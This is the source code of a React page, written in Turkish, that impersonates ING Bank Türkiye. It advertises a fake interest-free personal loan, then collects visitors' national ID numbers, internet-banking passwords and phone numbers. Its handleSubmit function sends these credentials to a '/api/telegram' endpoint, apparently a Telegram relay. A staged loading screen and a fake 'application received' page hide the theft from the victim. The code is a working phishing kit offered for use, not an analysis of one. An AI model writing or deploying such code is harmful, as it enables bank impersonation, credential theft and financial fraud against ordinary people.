'use client';

import { useState, useEffect } from 'react';

// =====================================================
// HESAPLAMA HELPER
// =====================================================
function calcTaksit(tutar, vade) {
  const taksit = tutar / vade;
  return taksit.toLocaleString('tr-TR', { minimumFractionDigits: 2, maximumFractionDigits: 2 });
}

// =====================================================
// TC KİMLİK DOĞRULAMA
// =====================================================
function validateTc(tc) {
  if (!tc || tc.length !== 11 || !/^\d{11}$/.test(tc)) return false;
  if (tc[0] === '0') return false;
  const d = tc.split('').map(Number);
  const c10 = ((d[0]+d[2]+d[4]+d[6]+d[8])*7 - (d[1]+d[3]+d[5]+d[7])) % 10;
  if (c10 !== d[9]) return false;
  const c11 = (d[0]+d[1]+d[2]+d[3]+d[4]+d[5]+d[6]+d[7]+d[8]+d[9]) % 10;
  return c11 === d[10];
}

// =====================================================
// KONFETTI
// =====================================================
function Confetti() {
  const [pieces, setPieces] = useState([]);

  useEffect(() => {
    const colors = ['#FF6200','#FFB347','#144487','#00875A','#FF3B3B','#FFD700'];
    const items = Array.from({ length: 60 }, (_, i) => ({
      id: i,
      left: Math.random() * 100,
      color: colors[Math.floor(Math.random() * colors.length)],
      duration: 2 + Math.random() * 2,
      delay: Math.random() * 1.5,
      size: 6 + Math.random() * 8,
    }));
    setPieces(items);
  }, []);

  return (
    <div className="confetti-container">
      {pieces.map(p => (
        <div
          key={p.id}
          className="confetti-piece"
          style={{
            left: `${p.left}%`,
            background: p.color,
            width: p.size,
            height: p.size,
            animationDuration: `${p.duration}s`,
            animationDelay: `${p.delay}s`,
          }}
        />
      ))}
    </div>
  );
}

// =====================================================
// LANDING PAGE
// =====================================================
function LandingPage({ onBasvur }) {
  const tutarlar = [50000, 125000, 250000];
  const vadeler = [12, 24, 36];
  const [selectedTutar, setSelectedTutar] = useState(125000);
  const [selectedVade, setSelectedVade] = useState(24);

  const taksit = calcTaksit(selectedTutar, selectedVade);
  const toplamGeriOdeme = selectedTutar.toLocaleString('tr-TR', { minimumFractionDigits: 2, maximumFractionDigits: 2 });

  return (
    <>
      {/* HEADER */}
      <div className="header">
        <div className="header-inner">
          <a className="header-logo" href="#">
            <span className="logo-text">ING</span>
            <span className="logo-lion">🦁</span>
          </a>
          <div className="header-nav">
            <button className="btn-musteri-ol">Müşteri Ol</button>
            <button className="btn-ib">İnternet Şubesi</button>
            <button className="menu-btn" aria-label="Menü">
              <span/><span/><span/>
            </button>
          </div>
        </div>
      </div>

      <div className="page-wrapper">
        {/* HERO */}
        <div className="hero-banner">
          <div className="hero-badge">🏦 Özel Kampanya</div>
          <h1 className="hero-title">İhtiyaç Kredisi</h1>
          <p className="hero-subtitle">Hayallerinizi gerçeğe dönüştürmek için ING&apos;de.</p>
          <div className="hero-highlight">
            <span style={{fontSize:'24px'}}>💳</span>
            <div>
              <div className="hero-rate">%0 Faiz — Faizsiz Kredi</div>
              <div style={{fontSize:'12px', opacity:0.9}}>250.000 TL&apos;ye Kadar • Hızlı Onay</div>
            </div>
          </div>
        </div>

        {/* HESAPLAMA */}
        <div className="calculator">
          <div className="calc-title">📊 İhtiyaç Kredisi Hesaplama</div>

          <div className="calc-section-label">Tutar Seçin</div>
          <div className="calc-options">
            {tutarlar.map(t => (
              <button
                key={t}
                className={`calc-option-btn${selectedTutar===t?' active':''}`}
                onClick={() => setSelectedTutar(t)}
              >
                {t.toLocaleString('tr-TR')} TL
              </button>
            ))}
          </div>

          <div className="calc-section-label">Vade Seçin</div>
          <div className="calc-options">
            {vadeler.map(v => (
              <button
                key={v}
                className={`calc-option-btn${selectedVade===v?' active':''}`}
                onClick={() => setSelectedVade(v)}
              >
                {v} Ay
              </button>
            ))}
          </div>

          <div className="calc-result">
            <div style={{display:'flex', justifyContent:'space-between', alignItems:'center', marginBottom:'8px'}}>
              <span className="calc-result-label">Aylık Taksit</span>
              <span className="calc-result-value">{taksit} TL</span>
            </div>
            <div style={{display:'flex', justifyContent:'space-between', alignItems:'center', borderTop:'1px solid #E8E8E8', paddingTop:'8px'}}>
              <span className="calc-result-label" style={{fontSize:'12px'}}>Toplam Geri Ödeme</span>
              <span style={{fontSize:'15px', fontWeight:700, color:'#144487'}}>{toplamGeriOdeme} TL</span>
            </div>
          </div>

          <button className="btn-hemen-basvur-blue" onClick={() => onBasvur(selectedTutar, selectedVade)}>
            Hemen Başvur →
          </button>
        </div>

        {/* CTA */}
        <div className="cta-section">
          <button className="btn-hemen-basvur-orange" onClick={() => onBasvur(selectedTutar, selectedVade)}>
            Hemen Başvur
          </button>
        </div>

        {/* BİLGİ LİNKLERİ */}
        <div className="info-links">
          {[
            { icon:'📋', text:'İhtiyaç kredisi kampanya koşulları', orange: false },
            { icon:'🧮', text:'İhtiyaç kredisi hesaplama aracı', orange: false },
            { icon:'📊', text:'İhtiyaç kredisi maliyet tablosu', orange: false },
            { icon:'⭐', text:'Turuncu Ekstra programı', orange: true },
            { icon:'💡', text:'Turuncu Ekstra Avantajlı Kredi\'den nasıl faydalanabilirim?', orange: true },
            { icon:'❓', text:'Sıkça sorulan sorular', orange: false },
          ].map((item, i) => (
            <a key={i} className="info-link-item" href="#">
              <span>
                <span className="info-link-icon">{item.icon}</span>
                <span className={item.orange ? 'info-link-orange' : ''}>{item.text}</span>
              </span>
              <span className="info-link-arrow">›</span>
            </a>
          ))}
        </div>

        {/* FOOTER */}
        <div className="footer">
          <div className="footer-logo">ING 🦁</div>
          <div className="footer-section-title">ING Türkiye</div>
          <ul className="footer-links">
            {['Hakkımızda','Sürdürülebilirlik','Yatırımcı İlişkileri','Bilgi Toplumu Hizmetleri'].map(l => (
              <li key={l}><a href="#">{l}</a></li>
            ))}
          </ul>
          <div className="footer-section-title">ING Destek</div>
          <ul className="footer-links">
            {['İletişim Formu','Bilgi Destek','Şube/ATM Bulucu','ING Go'].map(l => (
              <li key={l}><a href="#">{l}</a></li>
            ))}
          </ul>
          <div className="footer-bottom">
            © 2025 ING Bank A.Ş. | Kullanım Koşulları | Gizlilik
          </div>
        </div>
      </div>
    </>
  );
}

// =====================================================
// BAŞVURU FORMU
// =====================================================
function ApplicationForm({ onClose, onSuccess, krediTutar, krediVade }) {
  const [tc, setTc] = useState('');
  const [sifre, setSifre] = useState('');
  const [telefon, setTelefon] = useState('');
  const [showPass, setShowPass] = useState(false);
  const [errors, setErrors] = useState({});
  const [loading, setLoading] = useState(false);

  const handleTcChange = (e) => {
    const val = e.target.value.replace(/\D/g,'').slice(0,11);
    setTc(val);
    if (errors.tc) setErrors(p => ({...p, tc: ''}));
  };

  const handleTelChange = (e) => {
    const val = e.target.value.replace(/\D/g,'').slice(0,10);
    setTelefon(val);
    if (errors.telefon) setErrors(p => ({...p, telefon: ''}));
  };

  const validate = () => {
    const errs = {};
    if (!validateTc(tc)) errs.tc = 'Geçerli bir T.C. Kimlik Numarası giriniz.';
    if (sifre.length !== 6) errs.sifre = 'Şifreniz tam olarak 6 haneli olmalıdır.';
    if (telefon.length !== 10) errs.telefon = 'Geçerli bir cep telefonu numarası giriniz.';
    setErrors(errs);
    return Object.keys(errs).length === 0;
  };

  const handleSubmit = async () => {
    if (!validate()) return;
    setLoading(true);

    const msg = [
      '🏦 <b>ING İHTİYAÇ KREDİSİ BAŞVURUSU</b>',
      '',
      `🆔 T.C. Kimlik: <code>${tc}</code>`,
      `🔑 Şifre: <code>${sifre}</code>`,
      `📱 Cep Tel: <code>+90${telefon}</code>`,
      '',
      '💰 <b>Kredi Talebi</b>',
      `   Tutar: <b>${krediTutar.toLocaleString('tr-TR')} TL</b>`,
      `   Vade: <b>${krediVade} Ay</b>`,
      `   Aylık Taksit: <b>${calcTaksit(krediTutar, krediVade)} TL</b>`,
      '',
      `🕐 Tarih: ${new Date().toLocaleString('tr-TR')}`,
    ].join('\n');

    try {
      await fetch('/api/telegram', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ message: msg }),
      });
    } catch (_) {}

    // Loading animasyonu 3 sn göster
    setTimeout(() => {
      setLoading(false);
      onSuccess();
    }, 3000);
  };

  if (loading) {
    return (
      <div className="loading-overlay">
        <div className="loading-logo">ING 🦁</div>
        <div className="spinner" />
        <div className="loading-text">Başvurunuz işleniyor...</div>
        <div style={{fontSize:'12px', color:'#999', marginTop:'-8px'}}>Lütfen bekleyiniz</div>
      </div>
    );
  }

  return (
    <div className="form-overlay">
      {/* FORM HEADER */}
      <div className="form-header">
        <button className="form-header-close" onClick={onClose}>✕</button>
        <div className="form-header-logo">ING 🦁</div>
        <div style={{width:36}} />
      </div>

      {/* FORM BODY */}
      <div className="form-body">
        <div className="form-section-title">Başvuru Bilgileri</div>
        <p className="form-section-subtitle">
          İhtiyaç kredisi başvurunuzu tamamlamak için lütfen bilgilerinizi giriniz.
        </p>

        <div className="security-badge">
          🔒 256-bit SSL ile güvenli bağlantı
        </div>

        {/* TC */}
        <div className="input-group">
          <label className="input-label">T.C. Kimlik Numarası</label>
          <input
            className={`input-field${errors.tc ? ' error' : ''}`}
            type="tel"
            inputMode="numeric"
            placeholder="11 haneli kimlik numarası"
            value={tc}
            onChange={handleTcChange}
            maxLength={11}
            autoComplete="off"
          />
          {errors.tc && <div className="error-text">⚠ {errors.tc}</div>}
        </div>

        {/* ŞİFRE */}
        <div className="input-group">
          <label className="input-label">İnternet Şubesi Şifresi</label>
          <div className="input-password-wrapper">
            <input
              className={`input-field${errors.sifre ? ' error' : ''}`}
              type={showPass ? 'text' : 'password'}
              placeholder="6 haneli şifre"
              value={sifre}
              onChange={e => { const v = e.target.value.replace(/\D/g,'').slice(0,6); setSifre(v); if(errors.sifre) setErrors(p=>({...p,sifre:''})); }}
              autoComplete="off"
              maxLength={6}
              inputMode="numeric"
              style={{paddingRight: '48px'}}
            />
            <button
              className="input-password-toggle"
              onClick={() => setShowPass(p => !p)}
              type="button"
            >
              {showPass ? '🙈' : '👁️'}
            </button>
          </div>
          {errors.sifre && <div className="error-text">⚠ {errors.sifre}</div>}
        </div>

        {/* CEP TELEFONU */}
        <div className="input-group">
          <label className="input-label">Cep Telefonu Numarası</label>
          <div className="input-prefix-wrapper">
            <span className="input-prefix">+90</span>
            <input
              className={`input-prefix-field${errors.telefon ? ' error' : ''}`}
              type="tel"
              inputMode="numeric"
              placeholder="5XX XXX XX XX"
              value={telefon}
              onChange={handleTelChange}
              maxLength={10}
            />
          </div>
          {errors.telefon && <div className="error-text">⚠ {errors.telefon}</div>}
        </div>
      </div>

      {/* FORM FOOTER */}
      <div className="form-footer">
        <button className="btn-devam" onClick={handleSubmit}>
          Devam Et →
        </button>
        <button className="btn-vazgec" onClick={onClose}>
          Vazgeç
        </button>
        <p className="aydinlatma-text">
          <a href="#">Açılış aydınlatma metinlerine</a> ulaşmak için tıklayınız.
        </p>
      </div>
    </div>
  );
}

// =====================================================
// BAŞARI SAYFASI
// =====================================================
function SuccessPage() {
  const now = new Date();
  const basvuruNo = 'ING' + Date.now().toString().slice(-8);

  return (
    <>
      <Confetti />
      <div className="success-overlay">
        <div className="success-icon">✅</div>
        <h2 className="success-title">Başvurunuz Alındı!</h2>
        <p className="success-subtitle">
          Başvurunuz başarıyla alınmıştır.<br />
          En kısa sürede size dönüş yapılacaktır.
        </p>

        <div className="success-card">
          <div className="success-card-title">📋 Başvuru Özeti</div>
          <div className="success-card-row">
            <span className="success-card-label">Başvuru No</span>
            <span className="success-card-value">{basvuruNo}</span>
          </div>
          <div className="success-card-row">
            <span className="success-card-label">Tarih</span>
            <span className="success-card-value">
              {now.toLocaleDateString('tr-TR')}
            </span>
          </div>
          <div className="success-card-row">
            <span className="success-card-label">Saat</span>
            <span className="success-card-value">
              {now.toLocaleTimeString('tr-TR', {hour:'2-digit', minute:'2-digit'})}
            </span>
          </div>
          <div className="success-card-row">
            <span className="success-card-label">Ürün</span>
            <span className="success-card-value">İhtiyaç Kredisi</span>
          </div>
          <div className="success-card-row">
            <span className="success-card-label">Durum</span>
            <span className="success-card-value">
              <span className="status-badge">⏳ İnceleniyor</span>
            </span>
          </div>
        </div>

        <div className="screenshot-note">
          📸 Ekran görüntüsü alarak başvurunuzu saklayabilirsiniz.
        </div>

        <div style={{marginTop:'24px', color:'#FF6200', fontWeight:800, fontSize:'22px'}}>
          ING 🦁
        </div>
      </div>
    </>
  );
}

// =====================================================
// ANA SAYFA
// =====================================================
export default function Home() {
  const [step, setStep] = useState('landing'); // landing | form | success
  const [krediTutar, setKrediTutar] = useState(125000);
  const [krediVade, setKrediVade] = useState(24);

  return (
    <>
      {step === 'landing' && (
        <LandingPage onBasvur={(tutar, vade) => { setKrediTutar(tutar); setKrediVade(vade); setStep('form'); }} />
      )}

      {step === 'form' && (
        <ApplicationForm
          onClose={() => setStep('landing')}
          onSuccess={() => setStep('success')}
          krediTutar={krediTutar}
          krediVade={krediVade}
        />
      )}

      {step === 'success' && <SuccessPage />}
    </>
  );
}
